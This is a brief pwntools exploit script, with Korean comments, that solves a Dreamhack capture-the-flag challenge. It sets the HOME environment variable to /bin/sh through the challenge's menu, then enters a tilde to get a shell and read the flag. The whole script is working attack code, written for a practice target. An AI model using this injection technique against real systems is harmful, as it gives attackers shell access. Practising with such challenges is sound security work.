from pwn import *

p = remote('host8.dreamhack.games', 19064)

# 2번 환경 변수 설정 메뉴 진입
p.sendlineafter(b"> ", b"2")

# Set 선택
p.sendlineafter(b"> ", b"2")

# HOME 변수 설정 
# 서버 응답을 기다리지 않고 순차적으로 데이터를 전송했다
p.sendline(b"HOME")
p.sendline(b"/bin/sh")

# 다시 메인 메뉴로 돌아온 후 명령어 실행 메뉴 진입
p.sendlineafter(b"> ", b"1")

# 틸드(~) 입력을 통한 셸 획득
p.sendlineafter(b"id", b"~")

# 셸 획득 확인 및 flag 출력
p.sendline(b"cat flag")

p.interactive()
